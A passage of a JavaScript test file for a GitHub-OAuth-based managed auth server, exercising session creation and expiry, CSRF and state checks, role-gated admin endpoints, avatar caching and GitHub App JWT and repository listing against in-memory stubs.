// Managed auth server — the auth logic (crypto, sessions, the GitHub OAuth
// callback) against an in-memory SQLite store and a stubbed GitHub. The HTTP
// router + boot are smoke-covered separately; here we exercise the units that
// a live server can't easily prove (CSRF, token exchange, session lifecycle).
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { validateHeaderValue } from 'node:http'
import { Readable, Writable } from 'node:stream'
import { createVerify, generateKeyPairSync, randomUUID } from 'node:crypto'
import { mkdtemp, rm } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { DatabaseSync } from 'node:sqlite'
import { setImmediate } from 'node:timers/promises'
import { brotliDecompressSync } from 'node:zlib'

import { hashToken, randomToken, safeEqual } from '../server-managed/crypto.ts'
import { openSqliteManagedDb } from '../server-managed/db.ts'
import { createSession, endSession, handOverSession, readSession, runRequestPresence } from '../server-managed/session.ts'
import { OAuthError, buildLoginRedirect, ensureUserAccessToken, handleCallback, refreshUserToken } from '../server-managed/github-oauth.ts'
import { appJwt, collectRepos, githubAppConfigured, installUrl, listInstalledRepos, listUserRepos, mergeRepos, repoAccessToken } from '../server-managed/github-app.ts'
import { bundleIntegrity } from '../server-managed/bundle.ts'
import { createBundleStore } from '../server-managed/bundle-store.ts'
import { filterReportContent } from '../common/managed/report-filter.ts'
import { MAX_TRIAGE_HISTORY, parseTriageEntryPatch } from '../common/managed/triage.ts'
import { createManagedRequestHandler } from '../server-managed/http.ts'
import { managedCsv, managedCsvIds } from './_managed-csv.js'
import { defaultScanModels } from '../ui/scan/default-models.js'
import { createGithubIssue, parseIssueContext, prepareGithubIssue } from '../server-managed/github-issues.ts'
import { isIssueOAuthCallback, issueLoginRedirect, issueOAuthCallback } from '../server-managed/github-issue-oauth.ts'
import { sealUpload } from '../common/managed/upload-seal.ts'
import { readTeamResponse } from './_team-response.js'
import { at } from './_managed-annotation-keys.js'

// Authentication scenarios need real RSA signatures, but not a new key pair
// for every request fixture. The key-rotation cache tests use distinct keys in
// managed-installation-token-cache.test.js.
let signingKeys
function appKeyPair() {
  return signingKeys ??= generateKeyPairSync('rsa', { modulusLength: 2048 })
}

const config = {
  port: 8765, host: '127.0.0.1', dbPath: ':memory:', debug: false, trustProxyEnv: undefined,
  githubClientId: 'cid', githubClientSecret: 'secret',
  oauthCallbackUrl: 'http://127.0.0.1:8765/api/oauth/github/callback',
  cookieSecure: false, sessionCookieName: 'dvsid', sessionTtlMs: 3_600_000,
  maxReportBytes: 10_485_760, maxBundleBytes: 104_857_600,
}

// "name=value; Path=/; …" → "name=value" (the Cookie request-header form).
function cookiePair(setCookie) {
  return setCookie.split(';', 1)[0]
}

function jsonResponse(obj, status = 200) {
  return Promise.resolve(new Response(JSON.stringify(obj), { status, headers: { 'content-type': 'application/json' } }))
}

// Stub fetch: token JSON for the access_token URL, user JSON for /user.
function makeFetch(responses) {
  return (url) => {
    const u = String(url)
    if (u.includes('login/oauth/access_token')) return jsonResponse(responses.token ?? {})
    if (u.includes('api.github.com/user')) return jsonResponse(responses.user ?? {})
    if (u.startsWith('https://avatars.githubusercontent.com/')) {
      return Promise.resolve(new Response(responses.avatar ?? new Uint8Array([0x89, 0x50, 0x4e, 0x47]), { status: 200, headers: { 'content-type': 'image/png' } }))
    }
    return jsonResponse({}, 404)
  }
}

// In-memory AvatarStore double.
function fakeAvatarStore() {
  const map = new Map()
  return {
    map,
    put(uuid, contentType, bytes) { map.set(uuid, { contentType, bytes }); return Promise.resolve() },
    get(uuid) { return Promise.resolve(map.get(uuid) ?? null) },
  }
}

// In-memory BlobStore double for reports and bundles.
function fakeBlobStore() {
  const map = new Map()
  return {
    map,
    put(id, bytes) { map.set(id, bytes); return Promise.resolve(null) },
    get(id) { return Promise.resolve(map.get(id) ?? null) },
    open(id) {
      const bytes = map.get(id)
      return Promise.resolve(bytes ? { size: bytes.length, stream: Readable.from([bytes]) } : null)
    },
    delete(id) { map.delete(id); return Promise.resolve() },
  }
}

test('crypto: random tokens are unique 43-char base64url; hashing is deterministic; compare is exact', () => {
  assert.notEqual(randomToken(), randomToken())
  assert.match(randomToken(), /^[A-Za-z0-9_-]{43}$/u)
  assert.equal(hashToken('x'), hashToken('x'))
  assert.notEqual(hashToken('x'), hashToken('y'))
  assert.ok(safeEqual('abc', 'abc'))
  assert.ok(!safeEqual('abc', 'abd'))
  assert.ok(!safeEqual('abc', 'ab'))
})

test('getUser: one user by id, as listUsers has them, none for an id no user has', async (t) => {
  const db = openSqliteManagedDb(':memory:')
  t.after(() => db.close())
  const userId = await db.upsertUser({ githubUserId: 42, login: 'octocat', name: 'Octo', avatarUrl: null }, 1_000)
  await db.setUserRole(userId, 'triage')
  assert.deepEqual({ ...await db.getUser(userId) }, { id: userId, login: 'octocat', name: 'Octo', avatarUrl: null, role: 'triage' })
  const [listed] = await db.listUsers()
  assert.deepEqual([listed.id, listed.login, listed.role], [userId, 'octocat', 'triage'])
  assert.equal(await db.getUser('missing'), null)
})

test('last seen: session activity is independent of identity, role, and token updates', async (t) => {
  const db = openSqliteManagedDb(':memory:')
  t.after(() => db.close())
  const now = 1_000_000
  const user = { githubUserId: 42, login: 'octocat', name: null, avatarUrl: null }
  const userId = await db.upsertUser(user, now)
  const lastSeen = async () => (await db.listUsers()).find((u) => u.id === userId).lastSeenAt
  assert.equal(await lastSeen(), null, 'creating an identity alone is not evidence of a session')
  const { setCookie } = await createSession(config, db, user, now + 100)
  const cookie = cookiePair(setCookie)
  assert.equal(await lastSeen(), now + 100)
  await db.setUserRole(userId, 'triage')
  await db.setUserTokens(userId, { accessToken: 'background-refresh', refreshToken: null, expiresAt: null })
  await db.upsertUser({ ...user, name: 'Updated name' }, now + 200)
  assert.equal(await lastSeen(), now + 100, 'user mutations do not imply presence')
  assert.ok(await readSession(config, db, cookie, now + 300))
  assert.equal(await lastSeen(), now + 300, 'authenticated reads advance presence')
  await readSession(config, db, cookie, now + 250)
  assert.equal(await lastSeen(), now + 300, 'an older request cannot move presence backwards')
  assert.equal(await readSession(config, db, 'dvsid=missing', now + 400), null)
  assert.equal(await readSession(config, db, cookie, now + config.sessionTtlMs + 200), null)
  assert.equal(await lastSeen(), now + 300, 'invalid and expired sessions do not count')
  await endSession(config, db, cookie)
  assert.equal(await readSession(config, db, cookie, now + 500), null)
  assert.equal(await lastSeen(), now + 300, 'revoked sessions do not count')
  assert.equal((await db.listUsers())[0].lastActivityAt, null, 'reads do not create write activity')
})

test('last seen migration: only known session creation is backfilled, and reopening preserves presence', async (t) => {
  const dir = await mkdtemp(join(tmpdir(), 'managed-last-seen-'))
  t.after(() => rm(dir, { recursive: true, force: true }))
  const path = join(dir, 'managed.sqlite')
  let db = openSqliteManagedDb(path)
  const known = await db.upsertUser({ githubUserId: 1, login: 'known', name: null, avatarUrl: null }, 100)
  const unknown = await db.upsertUser({ githubUserId: 2, login: 'unknown', name: null, avatarUrl: null }, 100)
  await db.createSession({ id: 'known-session', userId: known, csrfToken: 'csrf', expiresAt: 1000 }, 200)
  await db.createSession({ id: 'earlier-session', userId: known, csrfToken: 'csrf', expiresAt: 1000 }, 150)
  await db.setUserRole(unknown, 'view')
  await db.close()
  // Reproduce the pre-migration schema while retaining actual session data.
  const legacy = new DatabaseSync(path)
  legacy.exec('ALTER TABLE managed_user DROP COLUMN last_seen_at')
  legacy.close()
  db = openSqliteManagedDb(path)
  const users = await db.listUsers()
  assert.equal(users.find((u) => u.id === known).lastSeenAt, 200)
  assert.equal(users.find((u) => u.id === unknown).lastSeenAt, null)
  await db.sessionWithUser('known-session', 300)
  await db.deleteExpiredSessions(2000)
  await db.close()
  db = openSqliteManagedDb(path)
  t.after(() => db.close())
  assert.equal((await db.listUsers()).find((u) => u.id === known).lastSeenAt, 300)
})

test('session: the gate\'s read handed once to the read after it that asks for it; any other read first, or another cookie, reads again', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const { setCookie } = await createSession(config, db, { githubUserId: 43, login: 'gate', name: null, avatarUrl: null }, now)
  const cookie = cookiePair(setCookie)
  let reads = 0
  const counted = read => (...args) => { reads++; return read(...args) }
  for (const name of ['sessionWithUser', 'getSessionWithUser']) db[name] = counted(db[name].bind(db))
  await runRequestPresence(async () => {
    const gate = await readSession(config, db, cookie, now)
    handOverSession(cookie, gate)
    assert.equal(await readSession(config, db, cookie, now, { handed: true }), gate, 'handed, nothing asked')
    assert.equal(reads, 1)
    assert.notEqual(await readSession(config, db, cookie, now, { handed: true }), gate, 'once only')
    assert.equal(reads, 2)
    handOverSession(cookie, gate)
    await readSession(config, db, cookie, now)
    assert.notEqual(await readSession(config, db, cookie, now, { handed: true }), gate, 'a recheck first: read again')
    assert.equal(reads, 4)
    handOverSession(cookie, gate)
    assert.equal(await readSession(config, db, 'dvsid=other', now, { handed: true }), null, 'another cookie\'s is its own')
    handOverSession(cookie, gate)
    assert.notEqual(await readSession(config, db, cookie, now, { handed: true, own: true }), gate, 'the signed-in session itself read')
  })
  assert.notEqual(await readSession(config, db, cookie, now, { handed: true }), null, 'outside a request, read')
})

test('session: create → read → expire → end', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const user = { githubUserId: 42, login: 'octocat', name: 'The Octocat', avatarUrl: 'https://x/y.png' }
  const { setCookie, csrfToken } = await createSession(config, db, user, now)
  const cookie = cookiePair(setCookie)
  assert.ok(cookie.startsWith('dvsid='))

  const s = await readSession(config, db, cookie, now)
  assert.ok(s)
  assert.match(s.user.id, /^[0-9a-f-]{36}$/u)
  assert.equal(s.user.login, 'octocat')
  assert.equal(s.session.csrfToken, csrfToken)

  // Unknown cookie → null; expired → null.
  assert.equal(await readSession(config, db, 'dvsid=nope', now), null)
  assert.equal(await readSession(config, db, cookie, now + config.sessionTtlMs + 1), null)

  await endSession(config, db, cookie)
  assert.equal(await readSession(config, db, cookie, now), null)
  await db.close()
})

test('db: without initial-admin configuration, all new users start with none and re-login preserves assigned roles', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const first = await createSession(config, db, { githubUserId: 1, login: 'alice', name: 'Alice', avatarUrl: null }, now)
  const second = await createSession(config, db, { githubUserId: 2, login: 'bob', name: null, avatarUrl: null }, now + 1000)

  const alice = (await readSession(config, db, cookiePair(first.setCookie), now)).user
  const bob = (await readSession(config, db, cookiePair(second.setCookie), now)).user
  assert.equal(alice.role, 'none')
  assert.equal(bob.role, 'none')
  await db.setUserRole(alice.id, 'admin')

  // Login preserves operator/admin approval; identity changes cannot grant a role.
  await createSession(config, db, { githubUserId: 1, login: 'alice2', name: 'Alice R', avatarUrl: null }, now + 2000)
  assert.equal((await readSession(config, db, cookiePair(first.setCookie), now)).user.role, 'admin')

  assert.equal(await db.setUserRole(bob.id, 'triage'), true)
  assert.equal((await readSession(config, db, cookiePair(second.setCookie), now)).user.role, 'triage')
  assert.equal(await db.setUserRole('00000000-0000-4000-8000-000000000000', 'view'), false)

  await db.setTriage('activity-finding', { color: 'red' }, bob.id, 'bob', now + 3000)

  const users = await db.listUsers()
  assert.deepEqual(users.map((u) => [u.login, u.role]), [['alice2', 'admin'], ['bob', 'triage']])
  assert.equal(users.find((u) => u.login === 'bob').lastActivityAt, now + 3000)
  await db.close()
})

test('GET /api/admin/scan/models: managed users receive the same starting catalogue as the UI', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const adminSess = await createSession(config, db, { githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, now)
  await db.setUserRole(adminSess.userId, 'admin')
  const manageSess = await createSession(config, db, { githubUserId: 2, login: 'bob', name: null, avatarUrl: null }, now + 1000)
  const noneSess = await createSession(config, db, { githubUserId: 3, login: 'cy', name: null, avatarUrl: null }, now + 2000)
  const manage = (await readSession(config, db, cookiePair(manageSess.setCookie), now)).user
  await db.setUserRole(manage.id, 'manage')
  const { send } = bundleHarness(db)
  const modelsPath = '/api/admin/scan/models'
  assert.equal((await send('GET', '/api/admin/models', cookiePair(adminSess.setCookie))).statusCode, 404)
  assert.equal((await send('GET', modelsPath, cookiePair(noneSess.setCookie))).statusCode, 403)
  assert.equal((await send('POST', modelsPath, cookiePair(adminSess.setCookie))).statusCode, 405)
  const response = await send('GET', modelsPath, cookiePair(manageSess.setCookie))
  assert.equal(response.statusCode, 200)
  const body = JSON.parse(response.body)
  assert.deepEqual(body, defaultScanModels())
  assert.equal(body.defaultModel, 'anthropic/claude-opus-5.6')
  assert.ok(body.models.some((model) => model.id === 'openai/gpt-6.2-astra-pro' && model.efforts.includes('max')))
  await db.close()
})

test('GET /api/admin/users: admin-only (401 unauth, 403 non-admin, 200 admin)', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const admin = await createSession(config, db, { githubUserId: 1, login: 'alice', name: 'Alice', avatarUrl: null }, now)
  await db.setUserRole(admin.userId, 'admin')
  const plain = await createSession(config, db, { githubUserId: 2, login: 'bob', name: null, avatarUrl: null }, now + 1000)

  let pending = Promise.resolve()
  const handler = createManagedRequestHandler({
    config, db, avatarStore: fakeAvatarStore(), reportStore: fakeBlobStore(), bundleStore: createBundleStore(fakeBlobStore(), fakeBlobStore()),
    originGate: { trustProxy: false, isOriginAllowed: () => true },
    isShuttingDown: () => false, track: (p) => { pending = p },
  })
  function mockRes() {
    return {
      statusCode: 0, body: '', ended: false,
      writeHead(s) { this.statusCode = s; return this },
      end(b) { if (b != null) this.body += b; this.ended = true; return this },
      get headersSent() { return this.ended },
    }
  }
  async function call(cookie) {
    const res = mockRes()
    handler({ method: 'GET', url: '/api/admin/users', headers: cookie ? { cookie } : {} }, res)
    await pending
    return res
  }

  assert.equal((await call(null)).statusCode, 401)
  assert.equal((await call(cookiePair(plain.setCookie))).statusCode, 403)
  const ok = await call(cookiePair(admin.setCookie))
  assert.equal(ok.statusCode, 200)
  assert.equal(JSON.parse(ok.body).users.length, 2)
  await db.close()
})

test('POST /api/admin/set-role: admin-only mutation, CSRF, not-self', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const adminSess = await createSession(config, db, { githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, now)
  await db.setUserRole(adminSess.userId, 'admin')
  const userSess = await createSession(config, db, { githubUserId: 2, login: 'bob', name: null, avatarUrl: null }, now + 1000)
  const admin = (await readSession(config, db, cookiePair(adminSess.setCookie), now)).user
  const bob = (await readSession(config, db, cookiePair(userSess.setCookie), now)).user

  let pending = Promise.resolve()
  const handler = createManagedRequestHandler({
    config, db, avatarStore: fakeAvatarStore(), reportStore: fakeBlobStore(), bundleStore: createBundleStore(fakeBlobStore(), fakeBlobStore()),
    originGate: { trustProxy: false, isOriginAllowed: () => true },
    isShuttingDown: () => false, track: (p) => { pending = p },
  })
  function mockRes() {
    return {
      statusCode: 0, body: '', ended: false,
      writeHead(c) { this.statusCode = c; return this },
      end(b) { if (b != null) this.body += b; this.ended = true; return this },
      get headersSent() { return this.ended },
    }
  }
  async function post(cookie, csrf, payload) {
    const res = mockRes()
    const headers = { 'content-type': 'application/json' }
    if (cookie) headers.cookie = cookie
    if (csrf) headers['x-csrf-token'] = csrf
    const req = new Readable({ read() {} })
    req.method = 'POST'
    req.url = '/api/admin/set-role'
    req.headers = headers
    handler(req, res)
    req.push(JSON.stringify(payload))
    req.push(null)
    await pending
    return res
  }
  const aCk = cookiePair(adminSess.setCookie)

  // Non-admin (bob) is refused.
  assert.equal((await post(cookiePair(userSess.setCookie), userSess.csrfToken, { userId: admin.id, role: 'none' })).statusCode, 403)
  // Missing CSRF is refused.
  assert.equal((await post(aCk, null, { userId: bob.id, role: 'view' })).statusCode, 403)
  // Admin can't change their OWN role.
  assert.equal((await post(aCk, adminSess.csrfToken, { userId: admin.id, role: 'view' })).statusCode, 403)
  // Invalid role → 400.
  assert.equal((await post(aCk, adminSess.csrfToken, { userId: bob.id, role: 'wizard' })).statusCode, 400)
  // Admin sets bob → triage.
  assert.equal((await post(aCk, adminSess.csrfToken, { userId: bob.id, role: 'triage' })).statusCode, 200)
  assert.equal((await readSession(config, db, cookiePair(userSess.setCookie), now)).user.role, 'triage')
  await db.close()
})

test('GET /api/avatar/<id>: approved users may fetch avatars (401 unauth, 404 missing), kept by the browser a while and asked again by their ETag', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const sess = await createSession(config, db, { githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, now)
  await db.setUserRole(sess.userId, 'view')
  const s = await readSession(config, db, cookiePair(sess.setCookie), now)
  const avatarStore = fakeAvatarStore()
  await avatarStore.put(s.user.id, 'image/png', Buffer.from([1, 2, 3]))

  let pending = Promise.resolve()
  const handler = createManagedRequestHandler({
    config, db, avatarStore, reportStore: fakeBlobStore(), bundleStore: createBundleStore(fakeBlobStore(), fakeBlobStore()),
    originGate: { trustProxy: false, isOriginAllowed: () => true },
    isShuttingDown: () => false, track: (p) => { pending = p },
  })
  function mockRes() {
    return {
      statusCode: 0, headers: {}, body: '', ended: false,
      writeHead(code, headers) { this.statusCode = code; this.headers = headers ?? {}; return this },
      end(b) { if (b != null) this.body += b; this.ended = true; return this },
      get headersSent() { return this.ended },
    }
  }
  async function get(url, cookie, headers = {}) {
    const res = mockRes()
    handler({ method: 'GET', url, headers: { ...headers, ...cookie ? { cookie } : {} } }, res)
    await pending
    return res
  }
  const ck = cookiePair(sess.setCookie)
  assert.equal((await get(`/api/avatar/${s.user.id}`, null)).statusCode, 401)
  const own = await get(`/api/avatar/${s.user.id}`, ck)
  assert.equal(own.statusCode, 200)
  assert.equal(own.headers['cache-control'], 'private, max-age=300, stale-while-revalidate=86400', 'a user\'s kept five minutes, then shown while asked again')
  assert.match(own.headers['etag'], /^"[\w-]{22}"$/u)
  // Asked again by the image kept: unchanged, none sent; another, sent.
  const kept = await get(`/api/avatar/${s.user.id}`, ck, { 'if-none-match': `"other", W/${own.headers['etag']}` })
  assert.deepEqual([kept.statusCode, kept.body, kept.headers['etag'], kept.headers['cache-control']], [304, '', own.headers['etag'], own.headers['cache-control']])
  assert.equal((await get(`/api/avatar/${s.user.id}`, ck, { 'if-none-match': '*' })).statusCode, 304, 'any image kept, by the wildcard')
  await avatarStore.put(s.user.id, 'image/png', Buffer.from([4, 5]))
  const changed = await get(`/api/avatar/${s.user.id}`, ck, { 'if-none-match': own.headers['etag'] })
  assert.equal(changed.statusCode, 200)
  assert.notEqual(changed.headers['etag'], own.headers['etag'])
  assert.equal((await get(`/api/avatar/${s.user.id}`, null, { 'if-none-match': changed.headers['etag'] })).statusCode, 401, 'access asked first')
  assert.equal((await get('/api/avatar/00000000-0000-4000-8000-000000000000', ck)).statusCode, 404)
  await db.close()
})

test('GET /api/avatar/app-<id>: a listed GitHub App\'s avatar, fetched from GitHub once and kept; no other app\'s', async t => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const sess = await createSession(config, db, { githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, now)
  await db.setUserRole(sess.userId, 'view')
  const fetched = []
  t.mock.method(globalThis, 'fetch', (input, options) => {
    fetched.push([String(input), options?.redirect])
    return Promise.resolve(new Response(Buffer.from([7, 7]), { headers: { 'content-type': 'image/jpeg' } }))
  })
  let pending = Promise.resolve()
  const avatarStore = fakeAvatarStore()
  const avatarGet = avatarStore.get
  let reads = 0
  avatarStore.get = (uuid) => { reads++; return avatarGet(uuid) }
  const handler = createManagedRequestHandler({
    config, db, avatarStore, reportStore: fakeBlobStore(), bundleStore: createBundleStore(fakeBlobStore(), fakeBlobStore()),
    originGate: { trustProxy: false, isOriginAllowed: () => true },
    isShuttingDown: () => false, track: (p) => { pending = p },
  })
  async function get(url, cookie) {
    const res = { statusCode: 0, headers: {}, body: Buffer.alloc(0), writeHead(code, headers) { this.statusCode = code; this.headers = headers ?? {} },
      end(b) { if (b != null) this.body = Buffer.concat([this.body, Buffer.from(b)]) } }
    handler({ method: 'GET', url, headers: cookie ? { cookie } : {} }, res)
    await pending
    return res
  }
  const ck = cookiePair(sess.setCookie)
  assert.equal((await get('/api/avatar/app-3115942', null)).statusCode, 401)
  for (let read = 0; read < 2; read++) {
    reads = 0
    const res = await get('/api/avatar/app-3115942', ck)
    assert.deepEqual([res.statusCode, res.headers['content-type'], [...res.body]], [200, 'image/jpeg', [7, 7]])
    assert.equal(reads, read === 0 ? 2 : 1, read === 0 ? 'read, fetched, read again' : 'one kept is read once')
    assert.equal(res.headers['cache-control'], 'private, max-age=86400', 'a public mark kept by the browser a day')
  }
  assert.deepEqual(fetched, [['https://avatars.githubusercontent.com/in/3115942', 'manual']], 'fetched once, redirects not followed')
  assert.equal((await get('/api/avatar/app-1', ck)).statusCode, 404, 'an app not listed is not fetched')
  assert.equal(fetched.length, 1)
  // Copilot, known by its GitHub account, by the mark the app draws itself:
  // its account's avatar is not fetched, nor is any account's not listed.
  assert.equal((await get('/api/avatar/user-198982749', ck)).statusCode, 404)
  assert.equal((await get('/api/avatar/user-1', ck)).statusCode, 404, 'an account not listed is not fetched')
  assert.equal(fetched.length, 1)
  await db.close()
})

test('buildLoginRedirect: GitHub authorize URL with a matching state cookie', () => {
  const { location, setCookie } = buildLoginRedirect(config)
  const u = new URL(location)
  assert.equal(u.origin + u.pathname, 'https://github.com/login/oauth/authorize')
  assert.equal(u.searchParams.get('client_id'), 'cid')
  assert.equal(u.searchParams.get('redirect_uri'), config.oauthCallbackUrl)
  assert.equal(u.searchParams.get('scope'), null) // GitHub App user-auth: no scope
  const state = u.searchParams.get('state')
  assert.ok(state)
  assert.equal(cookiePair(setCookie), `dvstate=${state}`)
})

test('handleCallback: valid state mints a session for the GitHub identity', async () => {
  const db = openSqliteManagedDb(':memory:')
  const state = 'thestate'
  const fetchImpl = makeFetch({
    token: { access_token: 'gho_x', token_type: 'bearer', scope: 'read:user' },
    user: { id: 7, login: 'mona', name: 'Mona', avatar_url: 'http://a/b' },
  })
  const result = await handleCallback(new URLSearchParams({ code: 'c', state }), `dvstate=${state}`, { config, db, fetchImpl })
  assert.equal(result.location, '/')
  const sessionCookie = result.setCookies.find((c) => c.startsWith('dvsid='))
  assert.ok(sessionCookie, 'a session cookie is set')

  const s = await readSession(config, db, cookiePair(sessionCookie), Date.now())
  assert.ok(s)
  assert.match(s.user.id, /^[0-9a-f-]{36}$/u)
  assert.equal(s.user.login, 'mona')
  assert.equal(s.user.role, 'none', 'even the first OAuth login requires approval')
  await db.close()
})

test('OAuth initial admin requires the configured GitHub ID and no other users', async t => {
  for (const initialAdminGithubId of [null, 7, 8]) {
    const db = openSqliteManagedDb(':memory:')
    t.after(() => db.close())
    const cfg = { ...config, initialAdminGithubId }
    const login = async (id, name) => {
      const result = await handleCallback(new URLSearchParams({ code: 'code', state: 'state' }), 'dvstate=state', {
        config: cfg, db, fetchImpl: makeFetch({ token: { access_token: 'token' }, user: { id, login: name } }),
      })
      const cookie = cookiePair(result.setCookies.find(value => value.startsWith('dvsid=')))
      return readSession(cfg, db, cookie, Date.now())
    }
    const first = await login(7, 'alice')
    assert.equal(first.user.role, initialAdminGithubId === 7 ? 'admin' : 'none')
    // Matching the login name does not match the immutable numeric identity.
    assert.equal((await login(8, 'alice')).user.role, 'none', 'a later user is never auto-promoted, even when allowlisted')
    await db.setUserRole(first.user.id, 'none')
    cfg.initialAdminGithubId = 7
    assert.equal((await login(7, 'renamed')).user.role, 'none', 'configured identity cannot undo revocation')
    cfg.initialAdminGithubId = 9
    assert.equal((await login(9, 'new-admin-candidate')).user.role, 'none', 'changing configuration cannot promote a new user in a populated DB')
  }
})

test('OAuth login recovers an initial administrator configured after their first sign-in', async t => {
  const db = openSqliteManagedDb(':memory:')
  t.after(() => db.close())
  const cfg = { ...config, initialAdminGithubId: null }
  const query = new URLSearchParams({ code: 'code', state: 'state' })
  const fetchImpl = makeFetch({ token: { access_token: 'token' }, user: { id: 7, login: 'owner' } })
  const login = async () => {
    const result = await handleCallback(query, 'dvstate=state', { config: cfg, db, fetchImpl })
    return cookiePair(result.setCookies.find(value => value.startsWith('dvsid=')))
  }
  const firstCookie = await login()
  const first = await readSession(cfg, db, firstCookie, Date.now())
  assert.equal(first.user.role, 'none')

  cfg.initialAdminGithubId = 7
  await assert.rejects(handleCallback(query, 'dvstate=wrong', { config: cfg, db, fetchImpl }), OAuthError)
  await assert.rejects(handleCallback(query, 'dvstate=state', {
    config: cfg, db, fetchImpl: makeFetch({ token: { error: 'bad_verification_code' } }),
  }), OAuthError)
  assert.equal((await readSession(cfg, db, firstCookie, Date.now())).user.role, 'none',
    'configuration, failed login, and session reads do not promote')

  const recovered = await readSession(cfg, db, await login(), Date.now())
  assert.equal(recovered.user.id, first.user.id)
  assert.equal(recovered.user.role, 'admin')
})

test('handleCallback: caches the user avatar through the store, keyed by uuid', async () => {
  const db = openSqliteManagedDb(':memory:')
  const avatarStore = fakeAvatarStore()
  const state = 'avst'
  const fetchImpl = makeFetch({
    token: { access_token: 'gho_x' },
    user: { id: 9, login: 'ava', name: 'Ava', avatar_url: 'https://avatars.githubusercontent.com/u/9?v=4' },
  })
  const result = await handleCallback(new URLSearchParams({ code: 'c', state }), `dvstate=${state}`, { config, db, avatarStore, fetchImpl })
  const sessionCookie = result.setCookies.find((c) => c.startsWith('dvsid='))
  const s = await readSession(config, db, cookiePair(sessionCookie), Date.now())
  assert.ok(s)
  assert.match(s.user.id, /^[0-9a-f-]{36}$/u)
  const cached = avatarStore.map.get(s.user.id)
  assert.ok(cached, 'avatar cached under the user uuid')
  assert.equal(cached.contentType, 'image/png')
  assert.ok(cached.bytes.length > 0)
  await db.close()
})

test('handleCallback: state mismatch is refused (400, no GitHub call)', async () => {
  const db = openSqliteManagedDb(':memory:')
  let called = false
  const fetchImpl = () => { called = true; return jsonResponse({}) }
  await assert.rejects(
    handleCallback(new URLSearchParams({ code: 'c', state: 'a' }), 'dvstate=b', { config, db, fetchImpl }),
    (e) => e instanceof OAuthError && e.status === 400,
  )
  assert.equal(called, false, 'CSRF check fails before any GitHub call')
  await db.close()
})

test('handleCallback: GitHub refusing the code surfaces as 502', async () => {
  const db = openSqliteManagedDb(':memory:')
  const state = 's'
  const fetchImpl = makeFetch({ token: { error: 'bad_verification_code' } })
  await assert.rejects(
    handleCallback(new URLSearchParams({ code: 'c', state }), `dvstate=${state}`, { config, db, fetchImpl }),
    (e) => e instanceof OAuthError && e.status === 502,
  )
  await db.close()
})

test('github-app: installUrl builds from the optional slug (null when unset)', () => {
  assert.equal(installUrl({ ...config }), null)
  assert.equal(installUrl({ ...config, githubAppSlug: 'my-app' }), 'https://github.com/apps/my-app/installations/new')
})

test('github-app: appJwt is a verifiable RS256 JWT; githubAppConfigured needs id + key', () => {
  const { privateKey, publicKey } = appKeyPair()
  const pem = privateKey.export({ type: 'pkcs1', format: 'pem' })
  const now = 1_700_000_000_000
  const [h, p, sig] = appJwt('appid-9', pem, now).split('.')
  assert.deepEqual(JSON.parse(Buffer.from(h, 'base64url').toString('utf8')), { alg: 'RS256', typ: 'JWT' })
  const payload = JSON.parse(Buffer.from(p, 'base64url').toString('utf8'))
  assert.equal(payload.iss, 'appid-9')
  assert.ok(payload.exp - payload.iat <= 600, 'lifetime within GitHub 10-min cap')
  assert.ok(createVerify('RSA-SHA256').update(`${h}.${p}`).verify(publicKey, Buffer.from(sig, 'base64url')), 'signature verifies')

  // The separate repositories App is "configured" only with id AND key.
  assert.equal(githubAppConfigured({ ...config }), false)
  assert.equal(githubAppConfigured({ ...config, githubAppId: '1' }), false)
  assert.equal(githubAppConfigured({ ...config, githubAppId: '1', githubAppPrivateKey: pem }), true)
})

test('mergeRepos: unions sources, dedupes by full name, sorts (later source wins)', () => {
  const pub = [{ fullName: 'o/zeta', private: false, htmlUrl: '' }, { fullName: 'o/alpha', private: false, htmlUrl: '' }]
  const priv = [{ fullName: 'o/alpha', private: true, htmlUrl: '' }, { fullName: 'o/beta', private: true, htmlUrl: '' }]
  const merged = mergeRepos(pub, priv)
  assert.deepEqual(merged.map((r) => r.fullName), ['o/alpha', 'o/beta', 'o/zeta'])
  assert.equal(merged.find((r) => r.fullName === 'o/alpha').private, true)
})

test('listInstalledRepos: aggregates the separate App\'s installations, skips archived', async () => {
  const pem = appKeyPair().privateKey.export({ type: 'pkcs1', format: 'pem' })
  const cfg = { ...config, githubAppId: '1', githubAppPrivateKey: pem, githubAppSlug: 'app' }
  const calls = []
  const fetchImpl = (url, opts) => {
    const u = String(url)
    calls.push(`${opts?.method ?? 'GET'} ${u}`)
    if (u.endsWith('/app/installations?per_page=100&page=1')) return jsonResponse([{ id: 11 }, { id: 22 }])
    if (u.includes('/app/installations/11/access_tokens')) return jsonResponse({ token: 'tok-11' })
    if (u.includes('/app/installations/22/access_tokens')) return jsonResponse({ token: 'tok-22' })
    if (u.includes('/installation/repositories')) {
      const repos = opts.headers.authorization === 'Bearer tok-11'
        ? [{ id: 1, full_name: 'o/zeta', private: true, html_url: 'https://github.com/o/zeta' },
           { id: 2, full_name: 'o/alpha', private: true, html_url: 'https://github.com/o/alpha' }]
        // install 22 re-sees alpha (dupe), adds beta, and an archived repo to skip
        : [{ id: 2, full_name: 'o/alpha', private: true, html_url: 'https://github.com/o/alpha' },
           { id: 3, full_name: 'o/beta', private: true, html_url: 'https://github.com/o/beta' },
           { id: 4, full_name: 'o/old', private: true, archived: true, html_url: 'https://github.com/o/old' }]
      return jsonResponse({ total_count: repos.length, repositories: repos })
    }
    return jsonResponse({}, 404)
  }
  const repos = await listInstalledRepos(cfg, fetchImpl)
  assert.deepEqual(repos.map((r) => r.fullName), ['o/alpha', 'o/beta', 'o/zeta']) // o/old archived-skipped
  // One installation-token mint per installation; not configured → empty + no calls.
  assert.equal(calls.filter((c) => c.startsWith('POST')).length, 2)
